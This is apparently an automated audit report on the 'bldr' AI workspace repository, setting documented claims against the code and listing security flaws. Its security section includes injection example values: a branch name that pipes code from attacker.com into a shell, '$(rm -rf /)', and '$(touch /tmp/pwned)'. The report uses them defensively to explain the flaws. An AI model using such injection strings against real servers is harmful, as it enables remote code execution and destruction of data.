# Repository Evidence & Engineering Assessment: bldr

**Assessment Engine:** Deterministic Repository Assessment & Evidence Engine  
**Target Repository:** `bldr` (`react-example@0.0.0` per `package.json`)  
**Date of Assessment:** 2026-08-30  
**Methodology:** Evidence-Based Audit (CLAIMED vs. IMPLEMENTED vs. VERIFIED)  
**Status:** COMPLETE  

---

## 1. Executive Summary & Assessment Metadata

### 1.1 Repository Identity & Archetype
- **Repository Name:** `bldr` (in `metadata.json` and `README.md`), configured as `react-example` in `package.json`.
- **System Classification:** Local-first, instruction-driven AI development runtime and workspace manager.
- **Architecture Type:** Monolithic full-stack application pairing a Node.js Express backend with a React 19 (Vite) single-page application and an embedded SQLite database (`mimo.db`).
- **Target Platform:** Web (Desktop & Mobile-first viewports), deployable as a container on Railway or Google Cloud Run.
- **Current Maturity Level:** **Early Functional Prototype / Proof of Concept (PoC)**. The core interactive loop and visual panels are operational, but critical foundational layers (test suites, security hardening, real multimodal models, mutation authority enforcement) remain incomplete, mocked, or bypassed.

### 1.2 The Empirical Verdict
The repository exhibits a significant divergence between **CLAIMED** capabilities (documented in `README.md`, `todo.md`, and `ARCHITECTURE_RUNTIME.md`) and **IMPLEMENTED** reality:

1. **AI Model Provider Discrepancy:** The `README.md` explicitly documents `GEMINI_API_KEY` as the primary key for model orchestration. In actual source code (`server.ts`, `src/lib/providers.ts`), the primary AI loop (`/api/ai`) exclusively routes to Xiaomi MiMo (`MIMO_API_KEY`) and OpenAI (`OPENAI_API_KEY`). Gemini is only utilized in a single auxiliary code-formatting endpoint (`/api/tools/format_code`).
2. **Multimodal Core is Mocked:** While `todo.md` marks "PHASE 3 — MiMo Adapter Layer (MULTIMODAL CORE)" as `[COMPLETED]`, `MiMoAdapter.ts` actually consists of hardcoded stubs returning Lorem Picsum placeholder images (`picsum.photos`) and static sample video URLs (`oceans.mp4`).
3. **Mutation Authority Bypassed in Server Routes:** While `ARCHITECTURE_RUNTIME.md` and `MIGRATION_PLAN.md` define `WorkspaceMutationService` as the strict, single Source of Truth (SSOT) for all filesystem mutations, multiple endpoints in `server.ts` continue to bypass it with direct `fs.promises` calls (`writeFile`, `mkdir`, `rm`).
4. **Zero Automated Testing:** `package.json` contains no `test` script, there are zero test files (`*.test.ts`, `*.spec.ts`) in the repository, and CI (`.github/workflows/ci.yml`) runs `npm test --if-present`, which silently passes without executing any assertions.
5. **Critical Security Vulnerabilities:** Multiple endpoints in `server.ts` (`/api/git/commit`, `/api/git/push`, `/api/tools/run_shell`, `cccService.ts`) use unescaped string interpolation with `child_process.exec`, permitting trivial Remote Code Execution (RCE) and command injection. There is zero authentication or access control on any API route.

---

## 2. Repository Inventory & File Structure

### 2.1 Technology Stack & Ecosystem
| Layer | Declared Technology | Actual Implementation | Evidence |
| :--- | :--- | :--- | :--- |
| **Backend Runtime** | Node.js (ESM), Express 4.22.1 | Express 4.22.1 served via `tsx` / Node ESM | `package.json:37`, `server.ts:1` |
| **Database** | SQLite (better-sqlite3 12.9.0) | Synchronous SQLite in WAL mode (`mimo.db`) | `server.ts:31-33`, `mimo.db` |
| **Frontend Framework** | React 19.0.1, Vite 6.2.3 | React 19 + TypeScript ~5.8.2 | `package.json:42,47,59` |
| **Styling & UI** | Tailwind CSS 4.1.14, Lucide React, Motion | Tailwind Vite plugin, Motion 12.23, Lucide icons | `src/index.css`, `package.json:25,39,40` |
| **Code Editor** | CodeMirror 6 | `@uiw/react-codemirror` with JS, Py, JSON, Ruby modes | `src/components/panels/FilesPanel.tsx:22-29` |
| **Realtime Transport**| Socket.io 4.8.3 | Bi-directional WebSocket events for file/presence | `server.ts:25-29`, `src/App.tsx:35` |
| **Context Engine** | Code Context Compiler (CCC) | Python CLI (`ccc-contextcompiler`) + `CCCService.ts` | `src/services/cccService.ts`, `.llm-context/` |
| **Testing** | Claimed in CI | **None** (No framework, no runner, no tests) | `package.json:6-13` |

### 2.2 Directory Structure & Key Artifacts
```
/
├── .github/workflows/ci.yml        # CI configuration (runs lint and if-present test)
├── .llm-context/                   # CCC-compiled context artifacts (JSON/Markdown)
├── artifacts/                      # Directory for generated plugin artifacts
├── src/
│   ├── components/
│   │   ├── arch/ArchitecturePanel.tsx # D3 force-directed dependency graph
│   │   ├── chat/ChatPanel.tsx         # Primary chat interface & AI interaction
│   │   ├── panels/                    # FilesPanel, DebuggerPanel, InfoPanel, Common.tsx
│   │   ├── PluginOutputPanel.tsx      # Media/artifact gallery viewer
│   │   └── ToolInspector.tsx          # Real-time tool execution trace inspector
│   ├── lib/
│   │   ├── mimo.ts                    # Client-side AI caller with abort controller
│   │   └── providers.ts               # Provider configs (mimo, openai)
│   ├── services/
│   │   ├── cccService.ts              # CCC CLI & remote execution wrapper
│   │   ├── InspectorService.ts        # Database queries for traces & artifacts
│   │   ├── MiMoAdapter.ts             # Multimodal generator stubs (mock data)
│   │   ├── PluginRuntime.ts           # Plugin registration & execution router
│   │   ├── TelemetryService.ts        # Event logging to SQLite debug_events
│   │   └── WorkspaceMutationService.ts# Filesystem mutation authority
│   ├── types/                         # TypeScript interfaces (events, plugins, domain)
│   ├── App.tsx                        # Main 7-tab application shell
│   └── main.tsx                       # React DOM entry point
├── server.ts                          # 1,892-line monolithic backend server
├── mimo.db                            # SQLite database (8 active tables)
├── package.json                       # Dependencies and build scripts
└── railway.toml                       # Railway deployment specification
```

### 2.3 Database Schema Inventory (`mimo.db`)
The SQLite database implements 8 core tables with WAL (Write-Ahead Logging) enabled (`server.ts:31-40`):
1. `projects`: Workspace container metadata (`id`, `name`, `created_at`, `settings`).
2. `repositories`: Git repository linkages per project (`id`, `project_id`, `url`, `branch`, `status`).
3. `files`: File tree cache (`id`, `project_id`, `path`, `content`, `size`, `hash`, `updated_at`).
4. `conversations`: Persisted chat history JSON (`project_id`, `messages`, `updated_at`).
5. `debug_events`: Event-sourcing log (`id`, `project_id`, `event_type`, `payload`, `timestamp`).
6. `artifacts`: Generated multimodal assets (`id`, `session_id`, `type`, `source`, `data`, `metadata`, `created_at`).
7. `tool_traces`: Execution log for agent tools (`id`, `session_id`, `type`, `input`, `output`, `timestamp`).
8. `fs_mutations`: Audit journal for file mutations (`id`, `project_id`, `type`, `path`, `content_before`, `content_after`, `status`, `timestamp`).

---

## 3. The Three-Tier Evidence Matrix: CLAIMED vs. IMPLEMENTED vs. VERIFIED

| Subsystem / Feature | Claimed (Documentation / Comments) | Implemented (Codebase Reality) | Verified Status | Evidence & Discrepancy Analysis |
| :--- | :--- | :--- | :--- | :--- |
| **Primary AI Orchestration** | "Google Gemini API key (`GEMINI_API_KEY`) for AI functionality" (`README.md:35,59`) | Primary chat proxy `/api/ai` only supports `mimo` and `openai`. `GEMINI_API_KEY` is only used in `/api/tools/format_code`. | **FAILED** (Discrepancy) | `src/lib/providers.ts:17-39` has no Gemini configuration. `/api/ai` fails with HTTP 500 if `MIMO_API_KEY` is absent. |
| **Filesystem Mutation Authority** | "All write, delete, replace operations MUST route through `WorkspaceMutationService`." (`ARCHITECTURE_RUNTIME.md:41-47`) | `WorkspaceMutationService.ts` exists, but `server.ts` has multiple direct `fs.promises` calls in `/api/tools/*` endpoints. | **PARTIALLY IMPLEMENTED** (Bypassed) | `server.ts:442` (`writeFile`), `server.ts:545` (`rm`), and `server.ts:874` (`mkdir`) execute disk mutations without calling the service. |
| **Multimodal Generation Core** | "PHASE 3 — MiMo Adapter Layer (MULTIMODAL CORE) [COMPLETED]" (`todo.md:27-35`) | `MiMoAdapter.ts` contains static mock methods returning Lorem Picsum URLs and an external MP4 link. | **STUB / MOCKED** | `src/services/MiMoAdapter.ts:19` (`picsum.photos`) and `line 40` (`vjs.zencdn.net/v/oceans.mp4`). No real models invoked. |
| **Replay & Causal Debugger** | "Full determinism replay system: reconstruct state at any historical commit/event" (`REPLAY_INTEGRITY.md:1-15`) | Events are recorded to SQLite (`debug_events`). UI displays buttons for `Replay` and `Causal Link`, but neither has an `onClick` handler. | **STUB / UI ONLY** | `src/components/ToolInspector.tsx:170-175`: Buttons are inert JSX. `todo.md:73` states: "5.5 Replay System (Backend Stubbed, UI Button exists)". |
| **Code Context Compiler (CCC)** | "Extracts repository intelligence, symbols, dependencies, and shapes into `.llm-context`" (`README.md:22-26`) | `CCCService.ts` executes `ccc` CLI commands. Context files generated in `/.llm-context/`. | **VERIFIED** | CCC Python CLI was installed and successfully executed (`ccc setup`). Generated 14 structured artifacts in `/.llm-context/`. |
| **Dry-Run Change Protection** | "Dry-run mutation previews before committing changes to disk" (`README.md:18`) | `WorkspaceMutationService.preview()` generates unified diffs using jsdiff. | **VERIFIED** | `src/services/WorkspaceMutationService.ts:60-95` implements functional diff generation without disk mutation. |
| **Automated Testing Suite** | "Run test verification with `npm test`" implied by CI pipeline (`.github/workflows/ci.yml:21`) | `package.json` has NO `"test"` script. Repository contains 0 test files. | **ABSENT** | `npm test` does not exist. CI uses `npm test --if-present` to evade failure. |
| **TypeScript Compilation & Build** | "Production build via `npm run build`" (`railway.toml:3`) | `tsc --noEmit` and `vite build` complete without errors. | **VERIFIED** | Executed `npm run lint && npm run build` successfully in 9.65s (producing `dist/`). |
| **Persistence Across Restarts** | "All data stored in `mimo.db`, `workspace/`, `uploads/` will persist in volume" (`RAILWAY.md:19`) | `DATA_DIR` environment variable configures base path for SQLite and storage directories. | **IMPLEMENTED** | Configured in `server.ts:31-33`. Verified volume path logic, but deployment environment is containerized local filesystem. |

---

## 4. Component & Subsystem Deep-Dive

### 4.1 Mutation Authority & Filesystem Governance
- **Claimed Design:** The core architectural thesis in `ARCHITECTURE_RUNTIME.md` is that the filesystem is the single Source of Truth (SSOT). All modifications must pass through `WorkspaceMutationService` to enforce dry-run previews, emit `RuntimeEvent` entries to `debug_events`, and stage changes in Git.
- **Implemented Reality:**
  - `src/services/WorkspaceMutationService.ts` contains high-quality mutation methods: `apply()`, `preview()`, `deleteFile()`, `deleteDirectory()`. It creates directories recursively, records mutations to SQLite `fs_mutations`, and stages modifications via `git.add()`.
  - **The Architectural Violation:** `server.ts` contains multiple endpoints that bypass `WorkspaceMutationService` completely:
    - Line 442 (`POST /api/tools/write_file`): Performs raw `fs.writeFile` unless routed through the service.
    - Line 545 (`POST /api/tools/delete_file`): Calls `fs.unlink(fullPath)` directly.
    - Line 874 (`POST /api/projects/:projectId/upload`): Uses `multer` and writes files directly to `workspaceRoot`.
    - Line 915 (`POST /api/import/zip`): Extracts ZIP entries directly using `adm-zip` into `./workspace/` without invoking mutation events.
- **Consequence:** Files added via ZIP import or direct tool calls do not trigger mutation event records, breaking causal auditability.

### 4.2 AI Model Orchestration & LLM Proxying
- **Claimed Design:** The `README.md` instructs users:
  ```bash
  # Add your GEMINI_API_KEY to .env
  npm run dev
  ```
  And labels `GEMINI_API_KEY` as: *"API key for Google Gemini model orchestration."*
- **Implemented Reality:**
  - In `server.ts` (lines 55, 613), `@google/genai` is instantiated:
    ```typescript
    const genAI = new GoogleGenAI({ apiKey: process.env.GEMINI_API_KEY || '' });
    ```
    However, `genAI` is referenced **exclusively in a single auxiliary endpoint**: `/api/tools/format_code` (line 594).
  - The central AI endpoint powering the agent, chat, and tool execution is `POST /api/ai` (`server.ts:777`). This route uses `axios` to proxy requests to `providerConfig.baseURL`.
  - In `src/lib/providers.ts`, the configured providers and models are:
    ```typescript
    export const PROVIDERS = {
      mimo: { baseURL: 'https://token-plan-ams.xiaomimimo.com/v1', apiKeyEnv: 'MIMO_API_KEY' },
      openai: { baseURL: 'https://api.openai.com/v1', apiKeyEnv: 'OPENAI_API_KEY' }
    };
    export const DEFAULT_PROVIDER: Provider = 'mimo';
    ```
- **Consequence:** If a user follows the README and provides only `GEMINI_API_KEY`, the chat interface will fail immediately on the first prompt with: `500: API key for mimo (MIMO_API_KEY) is not configured on the server.`

### 4.3 Multimodal Core & Plugin System
- **Claimed Design:** Documentation asserts a unified multimodal execution layer supporting text, image, video, and audio synthesis via MiMo and OpenAI.
- **Implemented Reality:**
  - `src/services/MiMoAdapter.ts` implements empty mock methods:
    ```typescript
    async generateImage(prompt: string): Promise<PluginArtifact> {
      const sanitizedSeed = prompt.substring(0, 50).replace(/[^a-zA-Z0-9]/g, '_');
      return {
        id: uuidv4(),
        type: "image",
        source: "mimo",
        data: `https://picsum.photos/seed/${sanitizedSeed}/800/600`, ...
      };
    }
    async generateVideo(prompt: string): Promise<PluginArtifact> {
      return {
        id: uuidv4(),
        type: "video",
        source: "mimo",
        data: "https://vjs.zencdn.net/v/oceans.mp4", ...
      };
    }
    async transcribeAudio(): Promise<string> {
      return "Transcribed text from MiMo";
    }
    ```
  - In `src/components/PluginOutputPanel.tsx`, the UI even includes custom regex sanitization to rewrite broken `via.placeholder.com` URLs to `placehold.co`.
- **Consequence:** No real multimodal generation occurs; the system serves static placeholder assets.

### 4.4 Context Compilation & CCC Integration
- **Claimed Design:** Dynamic repository context generation using the Code Context Compiler to eliminate hallucination in LLM prompts.
- **Implemented Reality:**
  - `src/services/cccService.ts` provides a FIFO queue (`processQueue`) to sequentialize CCC runs. It supports either a remote HTTP sidecar (`CCC_RUNTIME_URL`) or local CLI execution via `child_process.exec("ccc --quick-update")`.
  - When CCC is not installed on the system PATH, `checkAvailability()` catches the error and disables CCC queries without crashing.
  - When CCC is installed, `/.llm-context/` holds 14 extracted artifacts (`routes.txt`, `public-api.txt`, `external-dependencies.json`, `env-shape.txt`, `capabilities.json`, etc.).
- **Security Vulnerability:** `cccService.ts` line 110 interpolates `term` directly into the shell string:
  ```typescript
  await execAsync(`ccc query --type ${type} --format json "${term}"`, { cwd });
  ```
  If `term` contains double quotes and shell metacharacters (e.g. `"$(rm -rf /)"`), command execution occurs.

### 4.5 Observability, Audit & Telemetry
- **Claimed Design:** "100% Deterministic Event Graph" and full causal replay capability.
- **Implemented Reality:**
  - Logging is functional: `TelemetryService.ts` writes structured events to `debug_events` and tool traces to `tool_traces`.
  - The UI component `ToolInspector.tsx` successfully reads `/api/debug/events/:projectId` and renders a live, filterable stream of DOMAIN, AUDIT, and METRIC events.
  - **Replay Stub:** `ToolInspector.tsx` renders `<button className="..."><Play /> Replay</button>` and `<button className="..."><Clock /> Causal Link</button>` on line 170. Neither element contains an `onClick` handler. There is no backend endpoint to restore a prior event snapshot.

### 4.6 Frontend Architecture & UI/UX
- **Tabs & Navigation:** Implemented as a 7-tab single-page interface in `src/App.tsx`:
  1. `chat`: `ChatPanel.tsx` — AI conversation, token usage counters, latency display.
  2. `files`: `FilesPanel.tsx` — CodeMirror editor, tree navigator, file search, git commit/status.
  3. `preview`: Live iframe previewing `/preview/:projectId/index.html`.
  4. `arch`: `ArchitecturePanel.tsx` — D3 force-directed dependency graph consuming `/api/tools/analyze_dependencies`.
  5. `debug`: `DebuggerPanel.tsx` — Real-time event log powered by WebSockets.
  6. `inspector`: `ToolInspector.tsx` — Tool trace and causation inspection.
  7. `artifacts`: `PluginOutputPanel.tsx` — Gallery viewer for generated images/videos/audio with metadata cards.
- **Build Quality:** Fully builds under Vite 6 with React 19. All icons imported from `lucide-react`. Animations handled by `motion/react`.

---

## 5. README & Documentation Accuracy Audit

| Documentation File | Stated Claim | Verification Finding | Accuracy Rating |
| :--- | :--- | :--- | :--- |
| `README.md` | "API Key: Google Gemini API key (`GEMINI_API_KEY`) for AI functionality" | False. Primary chat/agent proxy requires `MIMO_API_KEY` or `OPENAI_API_KEY`. Gemini is only used for code formatting. | **MISLEADING** |
| `README.md` | "Automated test suite is currently UNSET in package.json. Run type verification with `npm run lint`." | True. `package.json` contains no test runner; `npm run lint` runs `tsc --noEmit`. | **ACCURATE** |
| `README.md` | "Mobile-First AI IDE: Engineered specifically for touch and small screens" | True. Responsive breakpoints (`lg:hidden`, touch targets, collapse triggers) are present throughout `ChatPanel`, `FilesPanel`, and `PluginOutputPanel`. | **ACCURATE** |
| `ARCHITECTURE_RUNTIME.md` | "Mutation Authority: Single authoritative service (`WorkspaceMutationService`)" | False. At least 4 endpoints in `server.ts` bypass this service and perform direct disk mutations. | **INACCURATE** |
| `todo.md` | "PHASE 3 — MiMo Adapter Layer (MULTIMODAL CORE) [COMPLETED]" | False. Methods return hardcoded placeholder URLs and strings; no real AI model API is connected. | **FALSE CLAIM** |
| `todo.md` | "PHASE 5 — Observability & Replay Engine: 5.5 Replay System (Backend Stubbed, UI Button exists)" | True. The UI button exists and has no handler; backend has no replay logic. | **ACCURATE** |
| `RAILWAY.md` | "Mount volume to exactly `/app/data` and configure `DATA_DIR=/app/data`" | True. `server.ts` respects `process.env.DATA_DIR` when creating `mimo.db` and workspace directories. | **ACCURATE** |

---

## 6. Verification, Testing & CI/CD Status

### 6.1 Automated Testing Status
- **Test Framework:** None configured (no Jest, Vitest, Mocha, or Playwright).
- **Test Files:** `0` test files located in the repository.
- **`package.json` Scripts:**
  ```json
  "scripts": {
    "dev": "tsx server.ts",
    "start": "node --import tsx server.ts",
    "build": "vite build",
    "preview": "vite preview",
    "clean": "rm -rf dist",
    "lint": "tsc --noEmit"
  }
  ```
- **CI Pipeline Analysis (`.github/workflows/ci.yml`):**
  ```yaml
  - run: npm run lint
  - run: npm test --if-present
  ```
  Because `"test"` is omitted from `package.json`, `npm test --if-present` exits with code `0` immediately. The CI pipeline produces a false sense of test coverage.

### 6.2 Empirical Static & Build Verification
The assessment engine executed the repository verification commands directly in the environment:
1. **TypeScript Type Checking (`npm run lint` -> `tsc --noEmit`):**
   - **Result:** PASSED (Exit code 0). No TypeScript compilation errors detected in `server.ts` or `/src`.
2. **Vite Production Bundle (`npm run build` -> `vite build`):**
   - **Result:** PASSED (Exit code 0).
   - **Output Artifacts:**
     - `dist/index.html` (0.41 kB)
     - `dist/assets/index-B9TAJme2.css` (50.25 kB)
     - `dist/assets/index-NWP5ARyJ.js` (1,705.61 kB)
   - **Duration:** 9.65s.

---

## 7. Security, Safety & Operational Vulnerabilities

### 7.1 Remote Code Execution & Command Injection (CWE-78)
Multiple endpoints in `server.ts` assemble shell commands using string interpolation and pass them directly to `child_process.exec`:
1. **Git Commit Endpoint (`server.ts:708`):**
   ```typescript
   await execAsync(`git commit -m "${message.replace(/"/g, '\\"')}"`, { cwd: projectPath });
   ```
   While double quotes are escaped, subshell invocations like `$(touch /tmp/pwned)` or backticks in `message` will execute with the server's user privileges.
2. **Git Push Endpoint (`server.ts:725`):**
   ```typescript
   await execAsync(`git push -u origin "${branch}"`, { cwd: projectPath });
   ```
   The `branch` parameter is taken directly from `req.body` without sanitation. An argument such as `main; curl attacker.com | sh` leads to arbitrary command execution.
3. **Run Shell Tool (`server.ts:654`):**
   The endpoint `/api/tools/run_shell` takes an arbitrary shell command string in `req.body.command` and executes it directly via `execAsync(command)`. While designed as a developer environment tool, this endpoint has no authorization, no sandboxing, and no command allowlist.

### 7.2 Zero Authentication & Authorization (CWE-306)
- Every endpoint (`/api/projects`, `/api/files/:projectId`, `/api/tools/*`, `/api/git/*`, `/api/debug/*`) is completely unauthenticated.
- Any network client can list all projects, read arbitrary source files, delete workspace directories, run arbitrary shell commands, or trigger Git operations.

### 7.3 Path Traversal Vulnerability (CWE-22)
In `server.ts:98`, `sanitizePath` attempts to prevent traversal:
```typescript
function sanitizePath(projectId: string, userPath: string): string {
  const projectRoot = path.resolve(WORKSPACE_DIR, projectId);
  const resolved = path.resolve(projectRoot, userPath);
  if (!resolved.startsWith(projectRoot)) {
    throw new Error('Path traversal attempt detected');
  }
  return resolved;
}
```
While this restricts paths resolving outside `projectRoot`, `server.ts` does not resolve symlinks (`fs.realpathSync`). If an imported ZIP file contains a symlink pointing to `/`, subsequent reads and writes through that symlink can access the host root filesystem.

---

## 8. Gap Analysis: Completed vs. Reality

| Task from `todo.md` / `MIGRATION_PLAN.md` | Status Marked in Docs | Reality in Codebase |
| :--- | :--- | :--- |
| "Phase 1: Workspace Mutation Service Authority" | COMPLETED | Incomplete. 4 routes in `server.ts` still bypass the service and write directly to disk. |
| "Phase 2: Remove direct fs calls in server.ts" | COMPLETED | Failed. Multiple direct `fs.promises.writeFile`, `fs.unlink`, `fs.mkdir` remain active. |
| "Phase 3: MiMo Adapter Layer (MULTIMODAL CORE)" | COMPLETED | Mocked. Only Lorem Picsum and oceans.mp4 hardcoded URLs exist. |
| "Phase 4: Caching Layer for CCC Context" | COMPLETED | Partially Implemented. CCC queue exists in `CCCService.ts`, but query results are not cached in SQLite or memory. |
| "Phase 5: Observability & Replay Engine" | IN PROGRESS | Replay engine is completely unbuilt (UI button has no handler; no backend replay endpoints). |
| "Phase 6: Backpressure & Queueing" | PLANNED | A rudimentary FIFO array queue exists in `CCCService.ts`, but there is no global job queue (e.g. BullMQ/Redis) or concurrency backpressure. |

---

## 9. Engineering Assessment & Prioritized Recommendations

### Priority 1: Critical (Security & Core Integrity)
1. **Eliminate Command Injection:** Replace all `child_process.exec` calls with `child_process.execFile` or `child_process.spawn`, passing arguments as discrete array elements rather than interpolated shell strings.
2. **Harmonize AI Provider Configuration:**
   - Either add Google Gemini (`@google/genai`) to `PROVIDERS` in `src/lib/providers.ts` and route `POST /api/ai` to Gemini when `GEMINI_API_KEY` is present;
   - OR update `README.md` and `.env.example` to explicitly state that `MIMO_API_KEY` (or `OPENAI_API_KEY`) is mandatory for the chat and tool agent loop.
3. **Enforce Mutation Authority Uniformity:** Refactor all remaining raw `fs.promises` operations in `server.ts` (`/api/tools/write_file`, `/api/tools/delete_file`, `/api/projects/:projectId/upload`, `/api/import/zip`) to delegate exclusively to `WorkspaceMutationService`.

### Priority 2: High (Reliability & Quality Assurance)
1. **Introduce Automated Testing:**
   - Install `vitest` or `jest`.
   - Add unit tests for `WorkspaceMutationService.ts` (verifying dry-run diffs, atomic writes, deletion boundaries).
   - Add integration tests for `server.ts` routes.
   - Configure `"test": "vitest run"` in `package.json` so CI exercises actual tests.
2. **Implement Real Multimodal Providers:** Replace the mock stubs in `MiMoAdapter.ts` with genuine API integrations (e.g. Google Imagen / Gemini Vision via `@google/genai` or OpenAI DALL-E) or explicitly label the adapter as a mock provider in the UI.

### Priority 3: Medium (Architecture & Observability)
1. **Complete or Remove Inert UI Controls:** The `Replay` and `Causal Link` buttons in `ToolInspector.tsx` should either be wired to an event-sourcing playback engine or visually disabled/badged with a "Coming Soon" label to prevent user confusion.
2. **Refactor Monolithic `server.ts`:** The 1,892-line `server.ts` houses route definitions, database initializations, socket handling, tool implementations, and git operations in a single file. Extract these into modular Express routers (`/src/server/routes/tools.ts`, `/src/server/routes/git.ts`, `/src/server/routes/projects.ts`).
